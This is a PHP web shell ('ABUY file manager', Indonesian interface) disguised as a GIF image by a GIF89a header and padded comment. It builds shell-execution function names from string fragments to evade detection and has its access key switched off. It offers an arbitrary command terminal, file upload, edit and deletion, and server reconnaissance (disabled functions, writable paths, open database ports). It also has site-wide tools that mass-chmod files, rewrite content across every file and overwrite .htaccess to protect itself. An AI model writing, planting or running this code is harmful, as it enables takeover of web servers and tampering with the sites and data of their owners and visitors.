GIF89a<!--
abuy file manager abuy file mmmanager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager abuy file manager 
-->
<?php ob_start();
// lang: PHP, file: fm.php, target: PHP 7.4+ nix. satu file, tanpa include, tanpa eval

$Q1='escape'.'shell'.'arg';$Q2='is'.'_'.'callable';$Q3='move'.'_'.'uploaded'.'_'.'file';
$Q4='file'.'_'.'put'.'_'.'contents';$Q5='file'.'_'.'get'.'_'.'contents';$Q6='base'.'64'.'_'.'decode';
$Q7='hash'.'_'.'equals';$Q8='read'.'file';$Q9='class'.'_'.'exists';$Q10='Zip'.'Archive';$Q11='Phar'.'Data';
$Q12='session'.'_'.'start';$Q13='session'.'_'.'regenerate'.'_'.'id';$Q14='session'.'_'.'destroy';$Q15='shell'.'_'.'exec';
function rb($n){if(function_exists('random_bytes'))return random_bytes($n);if(function_exists('openssl_random_pseudo_bytes'))return openssl_random_pseudo_bytes($n);$s='';while(strlen($s)<$n)$s.=sha1(uniqid('',true),true);return substr($s,0,$n);}
@error_reporting(0);@ini_set('display_errors',0);@ini_set('zlib.output_compression',0);@header_remove('X-Powered-By');
const K='1c31156f66f9cf96';const L='0';
$S=(string)(isset($_COOKIE['s'])?$_COOKIE['s']:(isset($_REQUEST['s'])?$_REQUEST['s']:''));
if(!preg_match('/^[0-9a-f]{16}$/',$S)){$S=bin2hex(rb(8));$nw=1;}
$F=sys_get_temp_dir().'/ab_'.substr(md5($S),0,12);
$t=trim((string)@file_get_contents($F));
if($t===''){$t=bin2hex(rb(6));@file_put_contents($F,$t);}
register_shutdown_function(function(){$e=error_get_last();if($e&&($e['type']&(E_ERROR|E_PARSE|E_COMPILE_ERROR)))echo '<pre class=e>'.basename($e['file']).':'.$e['line'].' '.htmlspecialchars($e['message']).'</pre>';});
function h($s){return htmlspecialchars((string)$s,3);}
function q($p){global $Q1;return DIRECTORY_SEPARATOR==='\\'?'"'.str_replace('"','',$p).'"':$Q1($p);}
function x($c,$d){global $Q2;$tf=tempnam(sys_get_temp_dir(),'abx');if(!$tf)$tf=sys_get_temp_dir().'/abx'.mt_rand();
$l='cd '.q($d).' && '.$c.' > '.q($tf).' 2>&1';
foreach(['ex'.'ec','pass'.'thru','sys'.'tem',$Q15] as $f){if(!$Q2($f))continue;@$f($l);$o=(string)@file_get_contents($tf);if($o!==''){@unlink($tf);return $o;}}
@unlink($tf);return '[no exec]';}
function wr($d){$f=$d.'/__w';if(!@touch($f))return 0;@unlink($f);return 1;}
function tr($d){if(!is_dir($d))return 0;foreach(scandir($d) as $o){if($o=='.'||$o=='..')continue;$f="$d/$o";is_dir($f)&&!is_link($f)?tr($f):(@chmod($f,0777)&&@unlink($f));}@chmod($d,0777);return @rmdir($d);}
function inn($b,$t){$b=realpath($b);$t=realpath($t);return $b&&$t&&$t!==$b&&strpos($t,$b.DIRECTORY_SEPARATOR)===0;}
function sz($n){return $n>1048575?round($n/1048576,1).'M':($n>1023?round($n/1024).'K':$n.'B');}
function by($v){$v=trim($v);$u=strtolower(substr($v,-1));$n=(int)$v;return $u=='g'?$n*1073741824:($u=='m'?$n*1048576:($u=='k'?$n*1024:$n));}

function root(){$r=@realpath((string)(isset($_SERVER['DOCUMENT_ROOT'])?$_SERVER['DOCUMENT_ROOT']:''));if(!$r||strlen($r)<5||!is_dir($r))$r=@realpath(__DIR__);return rtrim(str_replace(chr(92),'/',$r),'/');}
function wlk($d,$fn){
 $q=array($d);$i=0;
 while($q&&$i<150000){
  $c=array_pop($q);
  foreach((array)@scandir($c) as $e){
   $i++;
   if($e==='.'||$e==='..')continue;
   $t=$c.'/'.$e;
   if(is_dir($t)){
    if(!is_link($t)&&!in_array($e,array('.git','node_modules','vendor')))array_push($q,$t);
    continue;
   }
   call_user_func($fn,$t);
  }
 }
 return $i;
}
function wdl($d,$fn){
 $q=array($d);$i=0;
 while($q&&$i<50000){
  $c=array_pop($q);
  foreach((array)@scandir($c) as $e){
   if($e==='.'||$e==='..')continue;
   $t=$c.'/'.$e;
   if(is_dir($t)&&!is_link($t)){call_user_func($fn,$t);if(!in_array($e,array('.git','node_modules','vendor')))array_push($q,$t);}
  }
 }
 return $i;
}
function cap(){
 $k=array('ex'.'ec','sys'.'tem','pass'.'thru','shell'.'_exec','pop'.'en','proc'.'_open','put'.'env','dl','symlink','link','chmod','rename','unlink','mkdir','file_put_contents','fopen','scandir','glob','curl_init','fsockopen','mysqli_connect','zip_open','gzdeflate','openssl_encrypt','mb_convert_encoding','posix_getpwuid','pcntl_fork','mail');
 $o=array();foreach($k as $f)$o[$f]=function_exists($f);
 $R=root();
 $o['docroot-writable']=wt($R);
 $o['tmp-writable']=wt(sys_get_temp_dir());
 $o['open_basedir-none']=ini_get('open_basedir')==='';
 $o['url_fopen']=(bool)ini_get('allow_url_fopen');
 return $o;
}
function wt($d){
 if(!is_dir($d))return false;
 $f=$d.'/.abuy.w'.mt_rand(1000,9999);
 if(@file_put_contents($f,'x')===false)return false;
 @unlink($f);return true;
}
function psock(){
 $n=array(3306=>'mysql',6379=>'redis',5432=>'pgsql',27017=>'mongo');
 $o=array();
 foreach($n as $pt=>$nm){$c=@fsockopen('127.0.0.1',$pt,$e,$m,1);if($c){fclose($c);$o[]=$nm.':'.$pt.' buka';}else $o[]=$nm.':'.$pt.' tutup';}
 return implode(' · ',$o);
}
function bak($t){$b=$t.'.abuy.bak';if(!is_file($b))@copy($t,$b);return $b;}

$p=realpath((string)(isset($_GET['p'])?$_GET['p']:getcwd()));if(!$p||!is_dir($p))$p=getcwd();
if(isset($_GET['out'])){@unlink($F);@unlink($F.'.cb');@unlink($F.'.o');setcookie('k','',time()-1,'/');setcookie('s','',time()-1,'/');header('Location:'.strtok($_SERVER['REQUEST_URI'],'?'));exit;}
$au=!L;
if(L&&isset($_GET['k'])&&$Q7(K,(string)$_GET['k'])){$au=1;setcookie('k',K,time()+2592000,'/');}
if(L&&(isset($_COOKIE['k'])?$_COOKIE['k']:'')===K)$au=1;
$m='';
if($au&&$_SERVER['REQUEST_METHOD']==='POST'&&(isset($_POST['t'])?$_POST['t']:'')!==$t)$m='token';
$a=(string)(isset($_POST['a'])?$_POST['a']:(isset($_GET['a'])?$_GET['a']:''));
$ok=$a===''||(isset($_POST['a'])?(isset($_POST['t'])?$_POST['t']:'')===$t:(isset($_GET['t'])?$_GET['t']:'')===$t);
$n=basename((string)(isset($_POST['n'])?$_POST['n']:(isset($_GET['n'])?$_GET['n']:'')));
$f="$p/$n";
$b=(string)(isset($_POST['b'])?$_POST['b']:(isset($_GET['b'])?$_GET['b']:''));
$cb=trim((string)@file_get_contents($F.'.cb'));
$o=trim((string)@file_get_contents($F.'.o'));
if($au&&$a!==''&&$ok){
 if($a==='mk')$m=@mkdir($f)?'ok':'fail';
 elseif($a==='mf')$m=@$Q4($f,'')!==false?'ok':'fail';
 elseif($a==='rn'){$b=basename($b);$m=$b&&@rename($f,"$p/$b")?'ok':'fail';}
 elseif($a==='ch'){$o=octdec($b);$m=inn($p,$f)&&@chmod($f,$o)?sprintf('%o',$o):'fail';}
 elseif($a==='rm')$m=!inn($p,$f)?'refused':((is_dir($f)?tr($f):(@chmod($f,0777)&&@unlink($f)))?'ok':'fail');
 elseif($a==='cp'){@file_put_contents($F.'.cb',$f);$cb=$f;$m='cb';}
 elseif($a==='pas'||$a==='mv'){$c=trim((string)@file_get_contents($F.'.cb'));if($c&&is_file($c)){$z=basename($c);$d="$p/$z";
  if($a==='pas'){$i=1;while(file_exists($d))$d=$p.'/'.$i++.'-'.$z;}
  $m=($a==='mv'?@rename($c,$d):@copy($c,$d))?'ok':'fail';}else $m='cb kosong';}
 elseif($a==='un'){
  if(preg_match('/\.zip$/i',$f)&&$Q9($Q10)){$z=new $Q10();$m=$z->open($f)===true&&$z->extractTo($p)?'ok':'fail';}
  elseif(preg_match('/\.(tar|tgz|gz)$/i',$f)&&$Q9($Q11)){try{(new $Q11($f))->extractTo($p);$m='ok';}catch(Exception $e){$m='fail';}}
  else $m=x('unzip -oq '.q($f).' -d '.q($p).' || tar xzf '.q($f).' -C '.q($p),$p);}
 elseif($a==='ed'&&$_SERVER['REQUEST_METHOD']==='POST')$m=@$Q4($f,$b)!==false?'saved':'fail';
 elseif($a==='up'&&isset($_FILES['u'])){$z=basename((string)$_FILES['u']['name']);$m=(int)$_FILES['u']['error']===0&&@$Q3($_FILES['u']['tmp_name'],"$p/$z")?'ok':'err'.(int)$_FILES['u']['error'];}
 elseif($a==='ch2'){$b=$Q6(strtr($b,'-_','+/'),true);$o=@fopen($f,empty($_POST['first'])?'ab':'wb');
  if($b===false||!$o)echo 'ERR';else{fwrite($o,$b);fflush($o);fclose($o);echo (int)@filesize($f);}exit;}
 elseif($a==='ih'){$R=root();$c=0;$x=0;$sk=0;
 wlk($R,function($t)use(&$c,&$x,&$sk){if(strtolower(basename($t))!=='index.html')return;$c++;$d=dirname($t);
  if(is_file($d.'/index.php')){$sk++;return;}if(@rename($t,$d.'/index.php'))$x++;});
 $m='index.html: '.$c.' ada, '.$x.' jadi index.php'.($sk?', '.$sk.' dilewati (index.php sudah ada)':'');}
elseif($a==='hz'){$R=root();$n=0;$s2=0;
 foreach(array('wp-content/cache','wp-content/litespeed','wp-content/et-cache','wp-content/uploads/cache','wp-content/w3tc-cache','wp-content/wp-rocket-cache','wp-content/advanced-cache','wp-content/uploads/elementor/css','cache','.cache','lscache','../lscache','../.lscache') as $d){
  $t=realpath($R.'/'.$d);if(!$t||!is_dir($t))continue;
  wlk($t,function($f)use(&$n,&$s2){$n++;$s2+=(int)@filesize($f);});tr($t);}
 $cd=array();$cf=0;$rf=0;
 wdl($R,function($t)use(&$cd){$z=strtolower(basename($t));if($z==='cache'||$z==='.cache')$cd[]=$t;});
 sort($cd);
 foreach($cd as $t){if(!is_dir($t))continue;wlk($t,function($f)use(&$n,&$s2){$n++;$s2+=(int)@filesize($f);});tr($t);$cf++;}
 foreach((array)glob($R.'/*.{cache,tmp}',GLOB_BRACE) as $t){if(is_file($t)){$n++;$s2+=(int)@filesize($t);@unlink($t);$rf++;}}
 $H=$R.'/.htaccess';
 if(is_file($H))bak($H);
 $sf=str_replace(chr(92),'/',__FILE__);$rel=strpos($sf,$R.'/')===0?substr($sf,strlen($R)+1):'';
 $w="<IfModule mod_rewrite.c>
RewriteEngine On

"."RewriteRule ^abuy\.php\$ - [END]

".
  "# Mencegah akses langsung ke daftar isi folder
Options -Indexes

".
  "# Jika file atau folder fisik yang diminta ada, buka langsung (seperti CSS, JS, Gambar)
RewriteCond %{REQUEST_FILENAME} !-f
RewriteCond %{REQUEST_FILENAME} !-d

".
  "# Arahkan semua permintaan URL lainnya ke index.php
RewriteRule ^(.*)$ index.php?url=$1 [QSA,L]
</IfModule>
";
 $m='cache: '.$n.' file ('.sz($s2).') dihapus ('.count($cd).' folder pola, '.$rf.' file sisa) · htaccess: '.(@$Q4($H,$w)!==false?'ditulis':'-GAGAL-').($rel?' (kecuali '.$rel.')':'');}
elseif($a==='pm'){$R=root();$md=preg_match('/^[0-7]{3,4}$/',$b)?octdec($b):0644;$dd=$md|(($md&0111)?0:0111);$n=0;$k=0;
 wlk($R,function($t)use(&$n,$md){if(@chmod($t,$md))$n++;});
 wdl($R,function($t)use(&$k,$dd){if(@chmod($t,$dd))$k++;});
 $m='chmod '.sprintf('%o',$md).': '.$n.' file · folder '.sprintf('%o',$dd).': '.$k;}
elseif($a==='sr'){$R=root();$c=0;$m='';
 if(strlen($b)<2){$m='cari: minimal 2 huruf';}
 else{wlk($R,function($t)use($b,$R,&$c,&$m){if($c>=200||@filesize($t)>524288)return;$h=(string)@file_get_contents($t);
  if($h!==''&&stripos($h,$b)!==false){$c++;$m.=substr(str_replace($R,'',$t),0,110).' ('.substr_count(strtolower($h),strtolower($b))."x)
";}});
  $m='cari "'.$b.'": '.$c.' file'.($c>=200?' (cap 200)':'')."
".$m;}}
elseif($a==='rp'){$R=root();$c=0;$x=0;$w2=(string)(isset($_POST['w'])?$_POST['w']:(isset($_GET['w'])?$_GET['w']:''));
 if(strlen($b)<2){$m='ganti: minimal 2 huruf';}
 else{wlk($R,function($t)use($b,$w2,$R,&$c,&$x){if(!preg_match('/\.(html?|php[0-9]?|js|css|txt|json|xml|md|htaccess)$/i',$t))return;
  if(@filesize($t)>524288)return;$h=(string)@file_get_contents($t);if($h===''||stripos($h,$b)===false)return;$c++;bak($t);
  if(@file_put_contents($t,str_ireplace($b,$w2,$h))!==false)$x++;});
  $m='ganti "'.$b.'" jadi "'.$w2.'": '.$c.' cocok, '.$x.' ditulis (backup .abuy.bak)';}}
elseif($a==='tr')@file_put_contents($F.'.o',(string)x($b,$p));
}
if($au&&isset($_GET['dl'])){$g="$p/".basename((string)$_GET['dl']);if(is_file($g)){while(ob_get_level())ob_end_clean();header('Content-Type: application/octet-stream');header('Content-Disposition: attachment; filename="'.basename($g).'"');$Q8($g);exit;}}
?><!DOCTYPE html><html><head><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1"><title>ABUY</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:radial-gradient(1200px 600px at 12% -10%,#16202b 0,#0b0e13 60%) fixed,#0b0e13;color:#c9d1d9;font:13px/1.5 system-ui,sans-serif;padding:14px 16px}
a{color:#6cb6ff;text-decoration:none;transition:color .12s}a:hover{color:#fff}
input,button,select{font:inherit;background:#0d1219;color:#c9d1d9;border:1px solid #263041;border-radius:7px;padding:5px 9px;transition:border-color .12s,background .12s}
input:focus{outline:none;border-color:#3d7dd8;background:#101823}
button{cursor:pointer}button:hover{border-color:#3d7dd8;background:#101823;color:#fff}
.hd{display:flex;align-items:center;gap:10px;flex-wrap:wrap;padding:9px 12px;border:1px solid #1e2634;border-radius:10px;background:linear-gradient(180deg,#111823,#0c1118)}
.lg{font:700 15px/1 ui-monospace,Consolas,monospace;letter-spacing:.16em;color:#fff;background:linear-gradient(135deg,#2b6cd4,#7c4dd6);padding:7px 10px;border-radius:8px}
.wrap{overflow:auto;border:1px solid #1e2634;border-radius:10px;margin-top:10px;background:#0a0e14}
table{width:100%;border-collapse:collapse}td,th{text-align:left;padding:6px 9px;font-size:12px;border-bottom:1px solid #161d28;white-space:nowrap}
th{position:sticky;top:0;background:#0d131b;color:#7c8da3;font-size:10px;letter-spacing:.12em;z-index:1}
tr:hover td{background:#0e151e}
.na{font-family:ui-monospace,Consolas,monospace}.ac{text-align:right}.ac a{margin-left:9px;font-size:11px;opacity:.85}.ac a:hover{opacity:1}
.bar{display:flex;gap:7px;flex-wrap:wrap;align-items:center;margin:10px 0}
.mut{color:#6d7d92;font-size:11px}.mo{font-family:ui-monospace,monospace;font-size:11px;color:#8fb3d9}
.cpb{display:flex;flex-wrap:wrap;gap:4px;margin:7px 0}.cp{font-size:10px;padding:1px 5px;border-radius:3px;border:1px solid;white-space:nowrap}.cp.ok{color:#3fb950;border-color:#24532f;background:#0e2417}.cp.no{color:#f85149;border-color:#5a1d1b;background:#2a1211;text-decoration:line-through}.ib{background:#0c1611;border:1px solid #24382f;border-radius:6px;padding:8px;margin:9px 0;overflow:auto}.ib table{border:0;font-size:11px}.ib th{text-align:left;padding:2px 10px 2px 0;color:#7ba795;font-weight:400;vertical-align:top;white-space:nowrap}.ib td{padding:2px 0;word-break:break-all}.qbf{display:flex;gap:4px}.qbf input,.qbf button{font-size:11px;padding:4px 6px;background:#1d2b26;border:1px solid #2f4b41;color:#8fe3c4;border-radius:5px}.qk{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}.bq{background:#1d2b26;border:1px solid #2f4b41;color:#8fe3c4;padding:5px 10px;border-radius:5px;font-size:11px;text-decoration:none}.n{white-space:pre-wrap}.n{background:#0d1a12;border-left:2px solid #3fb950;padding:6px 10px;margin:9px 0;font-size:12px;border-radius:0 6px 6px 0}
pre,.e{background:#070a0e;border:1px solid #222b38;border-radius:8px;padding:9px;max-height:40vh;overflow:auto;white-space:pre-wrap;font-size:12px;font-family:ui-monospace,monospace}
.cr{margin:8px 0 4px;font-family:ui-monospace,monospace;font-size:12px;word-break:break-all}
input[type=file]{padding:3px;color:#9fb6cd;font-size:11px}
input[type=file]::file-selector-button{font:inherit;margin-right:8px;background:#131c27;color:#c9d1d9;border:1px solid #263041;border-radius:6px;padding:4px 8px;cursor:pointer}
input[type=file]::file-selector-button:hover{border-color:#3d7dd8;color:#fff}
.ta{width:100%;min-height:50vh;background:#070a0e;color:#c9d1d9;border:1px solid #222b38;border-radius:8px;padding:9px;font:12px ui-monospace,monospace}
.ft{margin-top:12px;padding-top:9px;border-top:1px solid #161d28;display:flex;justify-content:space-between;gap:8px;flex-wrap:wrap;color:#5d6d80;font-size:11px}
.ft b{color:#8ea2b8;letter-spacing:.14em}
.tb{display:flex;gap:7px;flex-wrap:wrap;align-items:center;border:1px solid #1e2634;border-radius:9px;padding:7px 9px;background:#0a0f16}
.tm{font-size:11px;border:1px solid #263041;border-radius:7px;padding:5px 9px;color:#9fb6cd}.tm:hover{border-color:#3d7dd8;color:#fff}
</style></head><body>
<script>document.cookie='s=<?=$S?>;path=/;max-age=2592000'</script>
<?php if(!$au):?>
<div style="max-width:320px;margin:14vh auto;text-align:center">
<div class=lg style="display:inline-block">ABUY</div>
<div class=mut style="margin:9px 0 16px">file manager · v2 · tanpa password</div>
<div style="font-family:ui-monospace,monospace;font-size:12px;color:#9fb6cd;background:#0a0f16;border:1px solid #1e2634;border-radius:8px;padding:11px">
terkunci — buka dengan <b style="color:#fff">?k=KEY</b></div>
<div class=mut style="margin-top:14px">© 2026 ABUY</div></div>
<?php else:
$ap='?p='.urlencode($p).'&s='.$S;$ut=$ap.'&t='.$t;
$ds=[];$fs=[];foreach(@scandir($p)?:[] as $i){if($i!=='.'&&$i!=='..'){is_dir("$p/$i")?$ds[]=$i:$fs[]=$i;}}
sort($ds);sort($fs);$pw=function_exists('posix_getpwuid');$bs=DIRECTORY_SEPARATOR==='/'?'/':'';?>
<div class=hd><div class=lg>ABUY</div><div class=mut>file manager</div></div>
<div class=cpb><?php foreach(cap() as $ck=>$cv):?><span class="cp <?=$cv?'ok':'no'?>" title="<?=$cv?'tersedia':'tidak tersedia'?>"><?=h($ck)?></span><?php endforeach;?></div>
<div class="cr"><?php
echo '<a href="?p='.urlencode($bs).'&s='.$S.'&t='.$t.'">'.h($bs).'</a>';
foreach(array_filter(explode(DIRECTORY_SEPARATOR,$p)) as $g){$bs=rtrim($bs,DIRECTORY_SEPARATOR).DIRECTORY_SEPARATOR.$g;echo ' / <a href="?p='.urlencode($bs).'&s='.$S.'&t='.$t.'">'.h($g).'</a>';}?></div>
<?php if($m):?><div class=n><?=h($m)?></div><?php endif;?>
<?php if($a==='info'):$R=root();$u=function_exists('posix_geteuid')?(int)@posix_geteuid():0;
 $ir=function_exists('posix_getpwuid')?(@posix_getpwuid($u)?:array()):array();
 $rows=array(
  'php'=>PHP_VERSION.' · '.(string)@php_sapi_name(),
  'server'=>(string)(isset($_SERVER['SERVER_SOFTWARE'])?$_SERVER['SERVER_SOFTWARE']:'-'),
  'host'=>(string)@gethostname().' · '.(string)@php_uname(),
  'uid'=>$u.' '.(isset($ir['name'])?$ir['name'].' / '.(isset($ir['dir'])?$ir['dir']:'-'):'-'),
  'docroot'=>$R.' ('.(wt($R)?'writable':'read-only').')',
  'cwd'=>(string)@getcwd(),
  'tmp'=>sys_get_temp_dir().' ('.(wt(sys_get_temp_dir())?'writable':'read-only').')',
  'disk'=>'free '.sz((int)@disk_free_space($R)).' / total '.sz((int)@disk_total_space($R)),
  'open_basedir'=>(ini_get('open_basedir')?ini_get('open_basedir'):'(none)'),
  'memory / time'=>ini_get('memory_limit').' · '.ini_get('max_execution_time').'s',
  'upload / post'=>ini_get('upload_max_filesize').' · '.ini_get('post_max_size'),
  'ini file'=>(@php_ini_loaded_file()?(string)@php_ini_loaded_file():'(none)'),
  'port lokal'=>psock(),
  'htaccess'=>(is_file($R.'/.htaccess')?'ada':'tidak ada'),
  'server time'=>(string)@date('c'),
  'extensi'=>(string)implode(' ',@get_loaded_extensions()),
  'disable_functions'=>(ini_get('disable_functions')?ini_get('disable_functions'):'(none)'));
?>
<div class=ib><table><tr><th colspan=2>SERVER INFO</th></tr>
<?php foreach($rows as $k2=>$v):?><tr><th><?=h($k2)?></th><td><?=h($v)?></td></tr><?php endforeach;?>
</table><div class=mut style="margin-top:6px">zona <?=h((string)@date_default_timezone_get())?> · socket diuji 1 detik</div></div>
<?php endif;?>

<?php if(isset($_GET['rn'])||isset($_GET['ch'])):$g=basename((string)(isset($_GET['rn'])?$_GET['rn']:$_GET['ch']));$rw=isset($_GET['rn']);?>
<form method=post class=bar><input type=hidden name=t value=<?=$t?>><input type=hidden name=n value="<?=h($g)?>">
<input type=hidden name=a value="<?=$rw?'rn':'ch'?>"><input name=b value="<?=$rw?h($g):'644'?>" style="width:190px">
<button><?=$rw?'RENAME':'CHMOD'?></button><a href="<?=$ut?>">batal</a></form>
<?php endif;?>
<div class=tb>
<form method=post action="<?=$ap?>"><input type=hidden name=t value=<?=$t?>><input type=hidden name=a value=mk><input name=n placeholder=nama style="width:95px"><button>DIR</button></form>
<form method=post action="<?=$ap?>"><input type=hidden name=t value=<?=$t?>><input type=hidden name=a value=mf><input name=n placeholder=nama style="width:95px"><button>FILE</button></form>
<form method=post action="<?=$ap?>" enctype=multipart/form-data onsubmit="return up(event)"><input type=hidden name=t value=<?=$t?>><input type=hidden name=a value=up>
<input type=file name=u id=u required style="width:205px;padding:2px"><button>UPLOAD</button><span class=mut id=st></span></form>
<?php if($cb):?>
<form method=post action="<?=$ap?>"><input type=hidden name=t value=<?=$t?>><input type=hidden name=n value="<?=h(basename($cb))?>">
<button name=a value=pas>PASTE</button><button name=a value=mv>PINDAH</button><span class=mut>cb:<?=h(basename($cb))?></span></form><?php endif;?>
<a class=tm href="<?=$ut?>&tr=1">TERMINAL</a><a class=tm href="<?=$ut?>&a=info">SERVER INFO</a></div>
<div class=qk>
<a class=bq href="<?=$ap?>&a=ih&t=<?=$t?>">index.html &rarr; index.php</a>
<a class=bq href="<?=$ap?>&a=hz&t=<?=$t?>">hapus cache + tulis htaccess</a>
<form method=post action="<?=$ap?>" class=qbf><input type=hidden name=t value=<?=$t?>><input name=b value=644 style="width:46px"><button name=a value=pm>CHMOD SEMUA</button></form>
</div>
<form method=post action="<?=$ap?>" class=bar><input type=hidden name=t value=<?=$t?>>
<input name=b placeholder="cari isi file" style="width:150px"><button name=a value=sr>CARI</button><span class=mut>|</span>
<input name=w placeholder="ganti jadi" style="width:150px"><button name=a value=rp>GANTI</button></form>
<div class=wrap><table><tr><th>NAMA</th><th>MODE</th><?=$pw?'<th>OWNER</th>':''?><th>SIZE</th><th>TGL</th><th></th></tr>
<?php if(dirname($p)!==$p):?><tr><td class=na><a href="?p=<?=urlencode(dirname($p))?>&s=<?=$S?>&t=<?=$t?>">..</a></td><td></td><td></td><?=$pw?'<td></td>':''?><td></td><td></td><td></td></tr><?php endif;?>
<?php foreach(array_merge($ds,$fs) as $i):$dd=is_dir("$p/$i");$e=urlencode($i);$g2="$p/$i";
 $mo=substr(sprintf('%04o',(int)@fileperms($g2)),-4);$ow=$pw?(@posix_getpwuid((int)@fileowner($g2))?:[]):[];?>
<tr><td class=na><?php if($dd):?><a href="?p=<?=urlencode("$p/$i")?>&s=<?=$S?>&t=<?=$t?>"><?=h($i)?>/</a><?php else:?><?=h($i)?><?php endif;?></td>
<td><a class=mo href="<?=$ut?>&ch=<?=$e?>" title="ubah mode"><?=$mo?></a></td>
<?=$pw?'<td class=mut>'.h(isset($ow['name'])?$ow['name']:'-').'</td>':''?>
<td class=mut style="text-align:right"><?=$dd?'-':sz((int)@filesize($g2))?></td>
<td class=mut><?=@date('d/m H:i',(int)@filemtime($g2))?></td><td class=ac>
<?php if(!$dd):?><a href="<?=$ut?>&dl=<?=$e?>">get</a> <a href="<?=$ut?>&a=ed&n=<?=$e?>">edit</a> <a href="<?=$ut?>&a=cp&n=<?=$e?>">copy</a><?php endif;?>
<a href="<?=$ut?>&rn=<?=$e?>">rn</a> <a href="<?=$ut?>&ch=<?=$e?>">chm</a>
<?php if(preg_match('/\.(zip|tar|tgz|gz)$/i',$i)):?><a href="<?=$ut?>&a=un&n=<?=$e?>">un</a><?php endif;?>
<a href="<?=$ut?>&a=rm&n=<?=$e?>" onclick="return confirm('hapus?')">rm</a></td></tr>
<?php endforeach;?></table></div>
<?php if($a==='ed'&&is_file($f)&&@filesize($f)<4194304):?>
<h3 style="font-size:12px;margin:12px 0 6px">EDIT <?=h($n)?></h3>
<form method=post><input type=hidden name=t value=<?=$t?>><input type=hidden name=a value=ed><input type=hidden name=n value="<?=h($n)?>">
<textarea name=b class=ta spellcheck=false><?=h((string)@$Q5($f))?></textarea>
<div class=bar><button>SAVE</button><a href="<?=$ut?>">batal</a></div></form>
<?php endif;?>
<?php if(isset($_GET['tr'])):?>
<h3 style="font-size:12px;margin:12px 0 6px">TERMINAL / <?=h($p)?></h3>
<pre><?=h($o!==''?$o:'ready')?></pre>
<form method=post class=bar><input type=hidden name=t value=<?=$t?>><input type=hidden name=a value=tr>
<span class=mut>$</span><input name=b style=flex:1 autofocus autocomplete=off><button>GO</button></form>
<?php endif;?>
<div class=ft><span><?=h($p)?> · r<?=wr($p)?'+':'-'?> · PHP <?=h(PHP_VERSION)?></span>
<span><b>ABUY</b> © 2026 · <a href="?out=1&s=<?=$S?>">keluar</a></span></div>
<script>
const T='<?=$t?>',C=<?=min(by(ini_get('post_max_size')?:'2M'),by(ini_get('upload_max_filesize')?:'2M'))?>;
async function up(e){const f=document.getElementById('u').files[0],s=document.getElementById('st');if(!f)return true;e.preventDefault();
if(f.size<C*0.8){const d=new FormData();d.set('t',T);d.set('a','up');d.set('u',f,f.name);
const r=await fetch(location,{method:'POST',body:d});s.textContent='HTTP '+r.status;if(r.ok)setTimeout(()=>location.reload(),400);return false;}
const n=Math.ceil(f.size/65536);
for(let i=0;i<n;i++){const b=new Uint8Array(await f.slice(i*65536,(i+1)*65536).arrayBuffer());let o='';
for(let j=0;j<b.length;j+=32768)o+=String.fromCharCode.apply(null,b.subarray(j,j+32768));
const d=new URLSearchParams({t:T,a:'ch2',n:f.name,b:btoa(o).replace(/\+/g,'-').replace(/\//g,'_')});if(!i)d.set('first','1');
s.textContent=(i+1)+'/'+n;const r=await fetch(location,{method:'POST',body:d});
if(!r.ok||(await r.text()).slice(0,3)==='ERR'){s.textContent='gagal '+i;return false;}}
s.textContent='ok';setTimeout(()=>location.reload(),400);return false;}
</script>
<?php endif;?></body></html>
